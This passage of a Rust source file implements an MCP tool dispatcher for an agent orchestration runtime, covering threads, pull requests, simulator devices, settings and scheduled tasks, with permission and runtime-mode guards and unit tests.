use std::path::PathBuf;
use std::sync::Arc;

use async_trait::async_trait;
use fondation_mcp::McpRuntimeBridge;
use fondation_protocol::{
    CommandEnvelope, InteractionMode, McpServerConfig, OrchestrationCommand, PeerLink, RuntimeMode,
    ScheduledTask, TurnItem, TurnItemKind,
};
use serde_json::{Value, json};

use crate::{FondationRuntime, devices, now_ms};

pub struct RuntimeMcpBridge {
    pub rt: Arc<FondationRuntime>,
}

#[async_trait]
impl McpRuntimeBridge for RuntimeMcpBridge {
    async fn call_tool(&self, tool: &str, args: Value) -> Result<Value, String> {
        let rt = &self.rt;
        // A call from a bot turn (`/mcp/bot/{home thread}`): what it launches, runs or schedules
        // carries the bot, so its stop, removal and turn end reach them (bots_glue.rs, C-1).
        let bot = crate::bots_glue::calling_bot();
        let note_run = |thread_id: &str, run_id: Option<&str>| {
            if let Some(b) = &bot {
                crate::bots_glue::note_bot_run(rt, b, thread_id, run_id);
            }
        };
        match tool {
            // ── Orchestrator & Capabilities ──
            "orchestrator_capabilities" => {
                let providers = rt.providers.list_statuses().await;
                Ok(json!({
                    "environment": rt.descriptor(),
                    "providers": providers,
                }))
            }
            "delegate_task" => {
                let parent_id = args
                    .get("parent_thread_id")
                    .or_else(|| args.get("thread_id"))
                    .and_then(Value::as_str)
                    .map(String::from)
                    .or_else(|| {
                        rt.store
                            .get_shell_snapshot(rt.descriptor())
                            .ok()
                            .and_then(|s| s.active_threads.first().map(|t| t.id.clone()))
                    })
                    .ok_or_else(|| "no parent thread available".to_string())?;
                let task = args
                    .get("task")
                    .and_then(Value::as_str)
                    .ok_or_else(|| "missing task".to_string())?
                    .to_string();
                let role = args
                    .get("role")
                    .and_then(Value::as_str)
                    .unwrap_or("Delegate")
                    .to_string();
                let provider = args
                    .pointer("/target/providerInstanceId")
                    .or_else(|| args.get("provider_instance_id"))
                    .and_then(Value::as_str)
                    .unwrap_or("replay")
                    .to_string();
                let model = args
                    .pointer("/target/model")
                    .or_else(|| args.get("model_id"))
                    .and_then(Value::as_str)
                    .map(String::from);
                let use_wt = args
                    .get("isolation")
                    .and_then(Value::as_str)
                    .map(|s| s == "worktree")
                    .unwrap_or(false);
                let child_id = format!("thr_{}", uuid::Uuid::now_v7().simple());
                let receipt = rt.dispatch(CommandEnvelope {
                    idempotency_key: format!("del_{child_id}"),
                    command: OrchestrationCommand::DelegateSubagent {
                        parent_thread_id: parent_id,
                        child_thread_id: child_id.clone(),
                        role,
                        prompt: task,
                        provider_instance_id: provider,
                        model_id: model,
                        use_worktree: use_wt,
                    },
                })?;
                note_run(&child_id, None);
                Ok(json!({
                    "childThreadId": child_id,
                    "receipt": receipt,
                    "status": "running",
                    "next": "wait_for_notification"
                }))
            }
            "task_status" | "t3_thread_wait" => {
                let tid = args
                    .get("childThreadId")
                    .or_else(|| args.get("thread_id"))
                    .and_then(Value::as_str)
                    .ok_or_else(|| "missing thread_id".to_string())?;
                let page = rt
                    .store
                    .get_thread_page(tid, None, 20)
                    .map_err(|e| e.to_string())?;
                Ok(json!({ "thread": page.thread, "recentItems": page.items }))
            }
            "task_cancel" | "t3_thread_interrupt" | "t3_thread_force_stop" => {
                let tid = args
                    .get("childThreadId")
                    .or_else(|| args.get("thread_id"))
                    .and_then(Value::as_str)
                    .ok_or_else(|| "missing thread_id".to_string())?
                    .to_string();
                let r = rt.dispatch(CommandEnvelope {
                    idempotency_key: format!("cancel_{}_{}", tid, now_ms()),
                    command: OrchestrationCommand::CancelRun {
                        thread_id: tid,
                        reason: "mcp_cancel".into(),
                    },
                })?;
                Ok(json!({ "cancelled": true, "receipt": r }))
            }

            // ── Threads ──
            "t3_thread_list" => {
                let shell = rt
                    .store
                    .get_shell_snapshot(rt.descriptor())
                    .map_err(|e| e.to_string())?;
                Ok(json!({ "threads": shell.active_threads, "settledCount": shell.settled_count }))
            }
            "t3_thread_read" => {
                let tid = args
                    .get("thread_id")
                    .or_else(|| args.get("threadId"))
                    .and_then(Value::as_str)
                    .ok_or_else(|| "missing thread_id".to_string())?;
                let page = rt
                    .store
                    .get_thread_page(tid, None, 80)
                    .map_err(|e| e.to_string())?;
                Ok(serde_json::to_value(page).unwrap_or_default())
            }
            "t3_thread_send" => {
                let tid = args
                    .get("thread_id")
                    .or_else(|| args.get("threadId"))
                    .and_then(Value::as_str)
                    .ok_or_else(|| "missing thread_id".to_string())?
                    .to_string();
                let text = args
                    .get("text")
                    .or_else(|| args.get("prompt"))
                    .and_then(Value::as_str)
                    .ok_or_else(|| "missing text".to_string())?
                    .to_string();
                let run_id = format!("run_{}", uuid::Uuid::now_v7().simple());
                note_run(&tid, Some(&run_id));
                let r = rt.dispatch(CommandEnvelope {
                    idempotency_key: format!("send_{run_id}"),
                    command: OrchestrationCommand::SendTurn {
                        sender: None,
                        model_options: None,
                        thread_id: tid,
                        run_id,
                        text,
                        attachments: vec![],
                        model_id: None,
                        provider_instance_id: None,
                        runtime_mode: None,
                        interaction_mode: None,
                    },
                })?;
                Ok(serde_json::to_value(r).unwrap_or_default())
            }
            "t3_queue" => {
                let tid = args
                    .get("thread_id")
                    .and_then(Value::as_str)
                    .ok_or_else(|| "missing thread_id".to_string())?
                    .to_string();
                let text = args
                    .get("text")
                    .and_then(Value::as_str)
                    .ok_or_else(|| "missing text".to_string())?
                    .to_string();
                let run_id = format!("run_{}", uuid::Uuid::now_v7().simple());
                // T3 `QueuedRunSender`: an agent's thread queues it ("<thread title>"), otherwise the app does
                // ("Sent by Fondation").
                let sender = match args.get("sender_thread_id").and_then(Value::as_str) {
                    Some(sid) => agent_sender(rt, sid),
                    None => fondation_protocol::QueuedSender {
                        attribution: "app".into(),
                        label: None,
                        thread_id: None,
                        task_id: None,
                    },
                };
                note_run(&tid, Some(&run_id));
                let r = rt.dispatch(CommandEnvelope {
                    idempotency_key: format!("q_{run_id}"),
                    command: OrchestrationCommand::QueueTurn {
                        thread_id: tid,
                        run_id,
                        text,
                        attachments: vec![],
                        sender: Some(sender),
                    },
                })?;
                Ok(serde_json::to_value(r).unwrap_or_default())
            }
            "t3_thread_launch" | "create_threads" => {
                let project_id = args
                    .get("project_id")
                    .and_then(Value::as_str)
                    .map(String::from)
                    .or_else(|| {
                        rt.store
                            .get_shell_snapshot(rt.descriptor())
                            .ok()
                            .and_then(|s| {
                                fondation_orchestrator::default_project(&s.projects)
                                    .map(|p| p.id.clone())
                            })
                    })
                    .ok_or_else(|| "no project registered".to_string())?;
                let title = args
                    .get("title")
                    .and_then(Value::as_str)
                    .unwrap_or("Launched thread")
                    .to_string();
                let provider = args
                    .get("provider_instance_id")
                    .and_then(Value::as_str)
                    .unwrap_or("replay")
                    .to_string();
                let tid = format!("thr_{}", uuid::Uuid::now_v7().simple());
                let runtime_mode = caller_runtime_mode(rt, bot.as_deref(), &args);
                rt.dispatch(CommandEnvelope {
                    idempotency_key: format!("ct_{tid}"),
                    command: OrchestrationCommand::CreateThread {
                        thread_id: tid.clone(),
                        project_id,
                        title: title.clone(),
                        provider_instance_id: provider,
                        model_id: None,
                        runtime_mode,
                        interaction_mode: InteractionMode::Default,
                        use_worktree: args
                            .get("use_worktree")
                            .and_then(Value::as_bool)
                            .unwrap_or(false),
                        base_branch: args
                            .get("base_branch")
                            .and_then(Value::as_str)
                            .map(String::from),
                        parent_thread_id: None,
                        link_origin: Some(
                            bot.as_deref().map_or_else(
                                || "mcp_launch".into(),
                                crate::bots_glue::spawn_origin,
                            ),
                        ),
                        is_side_chat: false,
                    },
                })?;
                if let Some(prompt) = args.get("prompt").and_then(Value::as_str) {
                    let run_id = format!("run_{}", uuid::Uuid::now_v7().simple());
                    let _ = rt.dispatch(CommandEnvelope {
                        idempotency_key: format!("st_{run_id}"),
                        command: OrchestrationCommand::SendTurn {
                            sender: args
                                .get("sender_thread_id")
                                .and_then(Value::as_str)
                                .map(|sid| agent_sender(rt, sid)),
                            model_options: None,
                            thread_id: tid.clone(),
                            run_id,
                            text: prompt.to_string(),
                            attachments: vec![],
                            model_id: None,
                            provider_instance_id: None,
                            runtime_mode: None,
                            interaction_mode: None,
                        },
                    });
                }
                Ok(
                    json!({ "thread_id": tid, "link": format!("[{title}](fondation://thread/{tid})") }),
                )
            }
            "t3_thread_update" | "t3_thread_configure" | "t3_thread_group" => {
                let tid = args
                    .get("thread_id")
                    .and_then(Value::as_str)
                    .ok_or_else(|| "missing thread_id".to_string())?
                    .to_string();
                let r = rt.dispatch(CommandEnvelope {
                    idempotency_key: format!("upd_{}_{}", tid, now_ms()),
                    command: OrchestrationCommand::UpdateThread {
                        thread_id: tid,
                        title: args.get("title").and_then(Value::as_str).map(String::from),
                        provider_instance_id: args
                            .get("provider_instance_id")
                            .and_then(Value::as_str)
                            .map(String::from),
                        model_id: args
                            .get("model_id")
                            .and_then(Value::as_str)
                            .map(String::from),
                        runtime_mode: None,
                        interaction_mode: None,
                        pinned: args.get("pinned").and_then(Value::as_bool),
                        group_name: args.get("group").and_then(Value::as_str).map(String::from),
                        project_id: None,
                    },
                })?;
                Ok(serde_json::to_value(r).unwrap_or_default())
            }
            "t3_thread_organize" => {
                let tid = args
                    .get("thread_id")
                    .and_then(Value::as_str)
                    .ok_or_else(|| "missing thread_id".to_string())?
                    .to_string();
                let settled = args.get("settled").and_then(Value::as_bool).unwrap_or(true);
                let r = rt.dispatch(CommandEnvelope {
                    idempotency_key: format!("org_{}_{}", tid, now_ms()),
                    command: OrchestrationCommand::SettleThread {
                        thread_id: tid,
                        settled,
                    },
                })?;
                Ok(serde_json::to_value(r).unwrap_or_default())
            }
            "t3_thread_search" => {
                let q = args.get("query").and_then(Value::as_str).unwrap_or("");
                let hits = rt.store.search(q, 20).map_err(|e| e.to_string())?;
                Ok(serde_json::to_value(hits).unwrap_or_default())
            }
            "t3_thread_transfer" => {
                let src = args
                    .get("thread_id")
                    .and_then(Value::as_str)
                    .ok_or_else(|| "missing thread_id".to_string())?
                    .to_string();
                let new_id = format!("thr_{}", uuid::Uuid::now_v7().simple());
                let r = rt.dispatch(CommandEnvelope {
                    idempotency_key: format!("fork_{new_id}"),
                    command: OrchestrationCommand::ForkThread {
                        new_thread_id: new_id.clone(),
                        source_thread_id: src.clone(),
                        up_to_ordinal: None,
                        title: args.get("title").and_then(Value::as_str).map(String::from),
                    },
                })?;
                // The history was copied with the fork, in its transaction (C6).
                note_run(&new_id, None);
                Ok(json!({ "new_thread_id": new_id, "receipt": r }))
            }

            // ── Projects & Worktrees ──
            "t3_project_list" => {
                let shell = rt
                    .store
                    .get_shell_snapshot(rt.descriptor())
                    .map_err(|e| e.to_string())?;
                Ok(serde_json::to_value(shell.projects).unwrap_or_default())
            }
            "t3_project_create" => {
                let name = args
                    .get("name")
                    .and_then(Value::as_str)
                    .ok_or_else(|| "missing name".to_string())?
                    .to_string();
                let root_path = args
                    .get("root_path")
                    .and_then(Value::as_str)
                    .ok_or_else(|| "missing root_path".to_string())?
                    .to_string();
                let pid = format!("prj_{}", uuid::Uuid::now_v7().simple());
                let r = rt.dispatch(CommandEnvelope {
                    idempotency_key: format!("cp_{pid}"),
                    command: OrchestrationCommand::CreateProject {
                        project_id: pid.clone(),
                        name,
                        root_path,
                    },
                })?;
                Ok(json!({ "project_id": pid, "receipt": r }))
            }
            "t3_project_delete" => {
                let pid = args
                    .get("project_id")
                    .and_then(Value::as_str)
                    .ok_or_else(|| "missing project_id".to_string())?
                    .to_string();
                let r = rt.dispatch(CommandEnvelope {
                    idempotency_key: format!("dp_{pid}_{}", now_ms()),
                    command: OrchestrationCommand::DeleteProject { project_id: pid },
                })?;
                Ok(serde_json::to_value(r).unwrap_or_default())
            }
            "t3_worktree_list" => {
                let root = self.resolve_project_root(&args)?;
                let wts = rt.git.list_worktrees(&root).map_err(|e| e.to_string())?;
                Ok(serde_json::to_value(wts).unwrap_or_default())
            }
            "t3_worktree_status" => {
                let root = self.resolve_project_root(&args)?;
                let st = rt.git.full_status(&root, None);
                Ok(serde_json::to_value(st).unwrap_or_default())
            }

            // ── Pull Requests & Issues ──
            "pull_request_list" => {
                let root = self.resolve_project_root(&args)?;
                let state = args.get("state").and_then(Value::as_str).unwrap_or("open");
                let prs = rt
                    .git
                    .list_pull_requests(&root, state, 25)
                    .map_err(|e| e.to_string())?;
                Ok(serde_json::to_value(prs).unwrap_or_default())
            }
            "pull_request_read" => {
                let root = self.resolve_project_root(&args)?;
                let num = args
                    .get("number")
                    .and_then(Value::as_u64)
                    .ok_or_else(|| "missing number".to_string())?;
                let pr = rt
                    .git
                    .get_pull_request(&root, num)
                    .map_err(|e| e.to_string())?;
                Ok(serde_json::to_value(pr).unwrap_or_default())
            }
            "pull_request_create" => {
                let root = self.resolve_project_root(&args)?;
                let title = args
                    .get("title")
                    .and_then(Value::as_str)
                    .ok_or_else(|| "missing title".to_string())?;
                let body = args.get("body").and_then(Value::as_str).unwrap_or("");
                let base = args.get("base").and_then(Value::as_str);
                let draft = args.get("draft").and_then(Value::as_bool).unwrap_or(false);
                let url = rt
                    .git
                    .create_pull_request(&root, title, body, base, draft)
                    .map_err(|e| e.to_string())?;
                Ok(json!({ "url": url }))
            }
            "pull_request_merge" => {
                let root = self.resolve_project_root(&args)?;
                let num = args
                    .get("number")
                    .and_then(Value::as_u64)
                    .ok_or_else(|| "missing number".to_string())?;
                let method = args
                    .get("method")
                    .and_then(Value::as_str)
                    .unwrap_or("squash");
                // Garde de fusion : l'agent doit donner la tête lue (headRefOid).
                let head = args.get("expected_head_sha").and_then(Value::as_str);
                let msg = rt
                    .git
                    .merge_pull_request(&root, num, method, head)
                    .map_err(|e| e.to_string())?;
                // T3 "Auto-settle merged threads": the calling thread and the threads linked to
                // the pull request settle (a working caller settles once its turn ends).
                let caller = args.get("thread_id").and_then(Value::as_str);
                crate::auto_settle::note_pull_request_terminal(rt, &root, num, true, caller);
                Ok(json!({ "merged": true, "output": msg }))
            }
            "pull_request_review" => {
                let root = self.resolve_project_root(&args)?;
                let num = args
                    .get("number")
                    .and_then(Value::as_u64)
                    .ok_or_else(|| "missing number".to_string())?;
                let event = args
                    .get("event")
                    .and_then(Value::as_str)
                    .unwrap_or("comment");
                let body = args.get("body").and_then(Value::as_str).unwrap_or("");
                let msg = rt
                    .git
                    .review_pull_request(&root, num, event, body)
                    .map_err(|e| e.to_string())?;
                Ok(json!({ "status": msg }))
            }
            "link_pull_request" | "link_issue" => {
                let tid = args
                    .get("thread_id")
                    .and_then(Value::as_str)
                    .unwrap_or("default");
                let url = args
                    .get("url")
                    .and_then(Value::as_str)
                    .ok_or_else(|| "missing url".to_string())?;
                let kind = if tool.contains("issue") {
                    "issue"
                } else {
                    "pr"
                };
                rt.store
                    .link_external(tid, kind, url, now_ms())
                    .map_err(|e| e.to_string())?;
                Ok(json!({ "linked": true, "url": url }))
            }
            "unlink_pull_request" | "unlink_issue" => {
                let tid = args
                    .get("thread_id")
                    .and_then(Value::as_str)
                    .unwrap_or("default");
                let url = args
                    .get("url")
                    .and_then(Value::as_str)
                    .ok_or_else(|| "missing url".to_string())?;
                let kind = if tool.contains("issue") {
                    "issue"
                } else {
                    "pr"
                };
                rt.store
                    .unlink_external(tid, kind, url)
                    .map_err(|e| e.to_string())?;
                Ok(json!({ "unlinked": true }))
            }
            "list_thread_pull_requests" | "list_thread_issues" => {
                let tid = args
                    .get("thread_id")
                    .and_then(Value::as_str)
                    .unwrap_or("default");
                let kind = if tool.contains("issue") {
                    "issue"
                } else {
                    "pr"
                };
                let urls = rt
                    .store
                    .list_external_links(tid, kind)
                    .map_err(|e| e.to_string())?;
                Ok(json!({ "urls": urls }))
            }
            "ci_logs" => {
                let root = self.resolve_project_root(&args)?;
                let run_id = args.get("run_id").and_then(Value::as_str);
                let logs = rt.git.ci_logs(&root, run_id).map_err(|e| e.to_string())?;
                Ok(json!({ "logs": logs }))
            }
            "list_issues" => {
                let root = self.resolve_project_root(&args)?;
                let state = args.get("state").and_then(Value::as_str).unwrap_or("open");
                let issues = rt
                    .git
                    .list_issues(&root, state, 25)
                    .map_err(|e| e.to_string())?;
                Ok(serde_json::to_value(issues).unwrap_or_default())
            }
            "create_issue" => {
                let root = self.resolve_project_root(&args)?;
                let title = args
                    .get("title")
                    .and_then(Value::as_str)
                    .ok_or_else(|| "missing title".to_string())?;
                let body = args.get("body").and_then(Value::as_str).unwrap_or("");
                let url = rt
                    .git
                    .create_issue(&root, title, body)
                    .map_err(|e| e.to_string())?;
                Ok(json!({ "url": url }))
            }

            // ── Devices (iOS Simulator) ──
            "device_list" => {
                let devs = tokio::task::spawn_blocking(devices::list_devices)
                    .await
                    .unwrap_or_default();
                Ok(serde_json::to_value(devs).unwrap_or_default())
            }
            "device_open" => {
                devices_agent_access(rt)?;
                let did = args
                    .get("deviceId")
                    .or_else(|| args.get("device_id"))
                    .and_then(Value::as_str)
                    .ok_or_else(|| "missing deviceId".to_string())?
                    .to_string();
                tokio::task::spawn_blocking(move || devices::boot_device(&did))
                    .await
                    .map_err(|e| e.to_string())??;
                Ok(json!({ "opened": true }))
            }
            "device_screenshot" => {
                devices_agent_access(rt)?;
                let did = args
                    .get("deviceId")
                    .or_else(|| args.get("device_id"))
                    .and_then(Value::as_str)
                    .ok_or_else(|| "missing deviceId".to_string())?
                    .to_string();
                let png = tokio::task::spawn_blocking(move || devices::screenshot_device_png(&did))
                    .await
                    .map_err(|e| e.to_string())??;
                let asset = rt
                    .assets
                    .put_bytes("simulator.png", "image/png", &png)
                    .map_err(|e| e.to_string())?;
                Ok(json!({ "asset": asset, "url": format!("/api/assets/{}", asset.hash_blake3) }))
            }
            "device_close" => {
                devices_agent_access(rt)?;
                let did = args
                    .get("deviceId")
                    .or_else(|| args.get("device_id"))
                    .and_then(Value::as_str)
                    .ok_or_else(|| "missing deviceId".to_string())?
                    .to_string();
                tokio::task::spawn_blocking(move || devices::shutdown_device(&did))
                    .await
                    .map_err(|e| e.to_string())??;
                Ok(json!({ "closed": true }))
            }

            // ── Preview & HTML Visuals ──
            t if crate::preview_browser::handles(t) => {
                crate::preview_browser::call_tool(rt, t, &args).await
            }
            t if crate::mcp_tools_prs::handles(t) => {
                crate::mcp_tools_prs::call_tool(rt, t, &args).await
            }
            t if crate::mcp_tools_issues::handles(t) => {
                crate::mcp_tools_issues::call_tool(rt, t, &args).await
            }
            t if crate::mcp_tools_threads::handles(t) => {
                crate::mcp_tools_threads::call_tool(rt, t, &args).await
            }
            t if crate::mcp_tools_attachments::handles(t) => {
                crate::mcp_tools_attachments::call_tool(rt, t, &args).await
            }
            "html_preview" => {
                let html = args.get("html").and_then(Value::as_str).unwrap_or("");
                Ok(json!({ "ok": true, "bytes": html.len(), "contentHeight": 320 }))
            }
            "html_render" => {
                let tid = args
                    .get("thread_id")
                    .and_then(Value::as_str)
                    .map(String::from)
                    .or_else(|| {
                        rt.store
                            .get_shell_snapshot(rt.descriptor())
                            .ok()
                            .and_then(|s| s.active_threads.first().map(|t| t.id.clone()))
                    })
                    .ok_or_else(|| "no active thread for html_render".to_string())?;
                let title = args
                    .get("title")
                    .and_then(Value::as_str)
                    .unwrap_or("Visual")
                    .to_string();
                let html = args
                    .get("html")
                    .and_then(Value::as_str)
                    .unwrap_or("")
                    .to_string();
                let height_px = args.get("height").and_then(Value::as_u64).unwrap_or(320) as u32;
                let st = rt.store.load_orchestrator_state().unwrap_or_default();
                let ord = *st.next_ordinal.get(&tid).unwrap_or(&2);
                let item = TurnItem {
                    id: format!("itm_{}", uuid::Uuid::now_v7().simple()),
                    thread_id: tid,
                    run_id: "html_render".into(),
                    ordinal: ord,
                    created_at_ms: now_ms(),
                    updated_at_ms: now_ms(),
                    kind: TurnItemKind::HtmlVisual {
                        title,
                        html,
                        height_px,
                    },
                };
                rt.dispatch(CommandEnvelope {
                    idempotency_key: format!("html_{}", item.id),
                    command: OrchestrationCommand::ProviderItemUpserted { item },
                })?;
                Ok(json!({ "rendered": true }))
            }

            // ── Environment, Settings, Theme, MCP, Peers, Schedules, Secrets ──
            "t3_environment_read" => Ok(serde_json::to_value(rt.descriptor()).unwrap_or_default()),
            "t3_environment_preferences_update" | "t3_theme_set" => {
                // Read failure is an error: defaulting here would save defaults over every
                // other setting of the user.
                let mut s = rt
                    .store
                    .get_settings()
                    .map_err(|e| format!("settings_read_failed: {e}"))?;
                if let Some(theme) = args.get("theme").and_then(Value::as_str) {
                    s.theme = theme.to_string();
                }
                if let Some(tr) = args.get("translucent_sidebar").and_then(Value::as_bool) {
                    s.translucent_sidebar = tr;
                }
                rt.store
                    .save_settings(&s, now_ms())
                    .map_err(|e| e.to_string())?;
                Ok(serde_json::to_value(s).unwrap_or_default())
            }
            "t3_theme_read" => {
                let s = rt.store.get_settings().unwrap_or_default();
                Ok(json!({ "theme": s.theme, "translucent_sidebar": s.translucent_sidebar }))
            }
            "t3_mcp_servers_read" => {
                let servers = rt.store.list_mcp_servers().map_err(|e| e.to_string())?;
                let servers: Vec<McpServerConfig> =
                    servers.iter().map(McpServerConfig::redacted).collect();
                Ok(serde_json::to_value(servers).unwrap_or_default())
            }
            "t3_mcp_server_update" => {
                let mut cfg: McpServerConfig =
                    serde_json::from_value(args).map_err(|e| e.to_string())?;
                if let Some(stored) = rt
                    .store
                    .list_mcp_servers()
                    .unwrap_or_default()
                    .into_iter()
                    .find(|s| s.name == cfg.name)
                {
                    cfg.keep_secrets_from(&stored);
                }
                rt.store
                    .upsert_mcp_server(&cfg, now_ms())
                    .map_err(|e| e.to_string())?;
                Ok(json!({ "saved": cfg.name }))
            }
            "t3_environment_links" => {
                let peers = rt.store.list_peer_links().map_err(|e| e.to_string())?;
                Ok(serde_json::to_value(peers).unwrap_or_default())
            }
            "t3_environment_link" => {
                let peer = PeerLink {
                    environment_id: args
                        .get("environment_id")
                        .and_then(Value::as_str)
                        .map(String::from)
                        .unwrap_or_else(|| format!("env_{}", uuid::Uuid::now_v7().simple())),
                    name: args
                        .get("hint")
                        .or_else(|| args.get("name"))
                        .and_then(Value::as_str)
                        .unwrap_or("Remote Mac")
                        .into(),
                    endpoint: args
                        .get("endpoint")
                        .and_then(Value::as_str)
                        .unwrap_or("wss://remote.local:7433")
                        .into(),
                    host_pubkey_b64: args
                        .get("pubkey")
                        .and_then(Value::as_str)
                        .unwrap_or_default()
                        .into(),
                    status: "paired".into(),
                    linked_at_ms: now_ms(),
                    access: args.get("access").and_then(Value::as_str).map(String::from),
                };
                rt.store
                    .upsert_peer_link(&peer, now_ms())
                    .map_err(|e| e.to_string())?;
                Ok(serde_json::to_value(peer).unwrap_or_default())
            }
            "t3_environment_unlink" => {
                let eid = args
                    .get("environment_id")
                    .and_then(Value::as_str)
                    .ok_or_else(|| "missing environment_id".to_string())?;
                rt.store.delete_peer_link(eid).map_err(|e| e.to_string())?;
                Ok(json!({ "unlinked": eid }))
            }
            "schedule_task" => {
                // A bot's task gets its own id (never one the caller names, which could replace
                // a user's task): a stop or the bot's removal disables it. Any other caller may
                // name a new id, never an existing one (H3).
                let id = match &bot {
                    Some(b) => crate::bots_glue::bot_task_id(b),
                    None => match args.get("id").and_then(Value::as_str) {
                        Some(id) => {
                            let tasks =
                                rt.store.list_scheduled_tasks().map_err(|e| e.to_string())?;
                            if tasks.iter().any(|t| t.id == id) {
                                tracing::warn!("mcp_schedule_task_existing_id_refused");
                                return Err(format!(
                                    "A scheduled task with id {id} already exists. Leave id out to create a new task."
                                ));
                            }
                            id.to_string()
                        }
                        None => format!("sch_{}", uuid::Uuid::now_v7().simple()),
                    },
                };
                let runtime_mode = caller_runtime_mode(rt, bot.as_deref(), &args);
                let task = ScheduledTask {
                    id,
                    project_id: args
                        .get("project_id")
                        .and_then(Value::as_str)
                        .unwrap_or("default")
                        .into(),
                    title: args
                        .get("title")
                        .and_then(Value::as_str)
                        .unwrap_or("Scheduled Task")
                        .into(),
                    prompt: args
                        .get("prompt")
                        .and_then(Value::as_str)
                        .ok_or_else(|| "missing prompt".to_string())?
                        .into(),
                    provider_instance_id: args
                        .get("provider_instance_id")
                        .and_then(Value::as_str)
                        .unwrap_or("claude-default")
                        .into(),
                    runtime_mode,
                    interval_secs: args
                        .get("interval_secs")
                        .and_then(Value::as_u64)
                        .unwrap_or(3600),
                    cron_expr: args.get("cron").and_then(Value::as_str).map(String::from),
                    enabled: true,
                    webhook_token: format!("whk_{}", uuid::Uuid::new_v4().simple()),
                    last_run_at_ms: None,
                    last_thread_id: None,
                    run_count: 0,
                };
                rt.store
                    .upsert_scheduled_task(&task, now_ms())
                    .map_err(|e| e.to_string())?;
                Ok(serde_json::to_value(task).unwrap_or_default())
            }
            "list_scheduled_tasks" => {
                let tasks = rt.store.list_scheduled_tasks().map_err(|e| e.to_string())?;
                Ok(serde_json::to_value(tasks).unwrap_or_default())
            }
            "delete_scheduled_task" => {
                let id = args
                    .get("id")
                    .and_then(Value::as_str)
                    .ok_or_else(|| "missing id".to_string())?;
                rt.store
                    .delete_scheduled_task(id)
                    .map_err(|e| e.to_string())?;
                Ok(json!({ "deleted": id }))
            }
            "run_scheduled_task_now" => {
                let id = args
                    .get("id")
                    .and_then(Value::as_str)
                    .ok_or_else(|| "missing id".to_string())?;
                let tid = rt.trigger_scheduled_task(id)?;
                note_run(&tid, None);
                Ok(json!({ "triggered": true, "thread_id": tid }))
            }
            "request_secret" => crate::secret_requests::request_secret(rt, &args).await,
            "t3_workflow" => {
                let wfs = rt.store.list_workflows().map_err(|e| e.to_string())?;
                Ok(serde_json::to_value(wfs).unwrap_or_default())
            }
            // Never answer "ok" for a tool nothing runs: the agent would believe it acted.
            _ => Err(format!(
                "not_implemented: {tool} is not available on this daemon"
            )),
        }
    }
}

/// Runtime mode of a thread or task an MCP call creates (H3): a bot turn's comes from the
/// bot's mode; any other call inherits the calling thread's mode, as `delegate_task` gives
/// its child the parent's. A caller that names no known thread gets Supervised, never Auto.
/// The managed policy ceiling applies on top.
pub(crate) fn caller_runtime_mode(
    rt: &FondationRuntime,
    bot: Option<&str>,
    args: &Value,
) -> RuntimeMode {
    let mode = match bot {
        Some(bot_id) => rt
            .bots
            .get()
            .and_then(|b| b.store.get_bot(bot_id).ok().flatten())
            .map(|b| b.mode.runtime_mode()),
        None => ["sender_thread_id", "parent_thread_id", "thread_id"]
            .iter()
            .find_map(|k| args.get(*k).and_then(Value::as_str))
            .and_then(|tid| {
                let state = rt.store.load_orchestrator_state().ok()?;
                state.threads.get(tid).map(|t| t.runtime_mode)
            }),
    };
    crate::managed_policy::clamp_runtime_mode(mode.unwrap_or(RuntimeMode::Supervised))
}

impl RuntimeMcpBridge {
    fn resolve_project_root(&self, args: &Value) -> Result<PathBuf, String> {
        if let Some(p) = args.get("root_path").and_then(Value::as_str) {
            return Ok(PathBuf::from(p));
        }
        let st = self
            .rt
            .store
            .load_orchestrator_state()
            .map_err(|e| e.to_string())?;
        if let Some(pid) = args.get("project_id").and_then(Value::as_str)
            && let Some(proj) = st.projects.get(pid)
        {
            return Ok(PathBuf::from(&proj.root_path));
        }
        if let Some(tid) = args.get("thread_id").and_then(Value::as_str)
            && let Some(cwd) = self.rt.resolve_thread_cwd(tid)
        {
            return Ok(cwd);
        }
        st.projects
            .values()
            .next()
            .map(|p| PathBuf::from(&p.root_path))
            .ok_or_else(|| "no project registered".to_string())
    }
}

/// Clé KV écrite par l'assistant "Set up devices" (Allow agents to control devices).
pub const DEVICES_AGENT_ACCESS_KEY: &str = "devices.agent_access";

/// Refuse les outils qui agissent sur un appareil quand l'accès des agents est coupé.
/// Absent = autorisé (comportement d'avant l'assistant) ; `false` explicite = refusé.
fn devices_agent_access(rt: &FondationRuntime) -> Result<(), String> {
    match rt.store.get_kv(DEVICES_AGENT_ACCESS_KEY) {
        Ok(Some(Value::Bool(false))) => Err(
            "Agents are not allowed to control devices. Turn on Allow agents to control devices in Set up devices."
                .to_string(),
        ),
        _ => Ok(()),
    }
}

/// T3 agent attribution: the sending thread's title and id ("Open thread").
fn agent_sender(rt: &FondationRuntime, sender_thread_id: &str) -> fondation_protocol::QueuedSender {
    fondation_protocol::QueuedSender {
        attribution: "agent".into(),
        label: rt
            .store
            .load_orchestrator_state()
            .ok()
            .and_then(|s| s.threads.get(sender_thread_id).map(|t| t.title.clone())),
        thread_id: Some(sender_thread_id.to_string()),
        task_id: None,
    }
}

#[cfg(test)]
mod device_access_tests {
    use super::*;
    use fondation_auth::{AssetStore, HostIdentity};
    use fondation_providers::ProviderRegistry;
    use fondation_store::FondationStore;

    #[tokio::test]
    async fn device_tools_are_refused_when_agent_access_is_off() {
        let dir = tempfile::tempdir().unwrap();
        let id = HostIdentity::load_or_create(&dir.path().join("id.json")).unwrap();
        let store = Arc::new(FondationStore::open(dir.path()).unwrap());
        let assets = Arc::new(AssetStore::new(dir.path().join("assets")).unwrap());
        let rt = FondationRuntime::new(
            id,
            Arc::clone(&store),
            assets,
            Arc::new(ProviderRegistry::default()),
            0,
        );
        let bridge = RuntimeMcpBridge { rt };

        store
            .put_kv(DEVICES_AGENT_ACCESS_KEY, &Value::Bool(false), now_ms())
            .unwrap();
        for tool in ["device_open", "device_screenshot", "device_close"] {
            let err = bridge
                .call_tool(tool, json!({ "deviceId": "fake-udid" }))
                .await
                .unwrap_err();
            assert!(
                err.contains("not allowed to control devices"),
                "{tool}: {err}"
            );
        }

        // Accès rétabli : la vérification laisse passer (l'appel échoue plus loin, sur l'argument manquant).
        store
            .put_kv(DEVICES_AGENT_ACCESS_KEY, &Value::Bool(true), now_ms())
            .unwrap();
        let err = bridge
            .call_tool("device_open", json!({}))
            .await
            .unwrap_err();
        assert_eq!(err, "missing deviceId");
    }

    #[tokio::test]
    async fn theme_set_never_saves_defaults_over_unreadable_settings() {
        let dir = tempfile::tempdir().unwrap();
